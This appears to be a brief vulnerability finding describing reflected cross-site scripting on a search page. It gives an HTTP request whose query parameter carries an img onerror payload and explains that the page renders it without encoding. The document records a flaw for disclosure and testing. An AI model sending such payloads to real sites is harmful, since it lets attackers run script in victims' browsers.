# XSS on search page via img onerror

```
GET /t/{{TENANT}}/search?q=<img src=x onerror=alert(1)> HTTP/1.1
Host: {{DEMO_HOST}}
```

The payload is rendered into the page without encoding, so the onerror handler runs in the victim's browser when they open a crafted link.
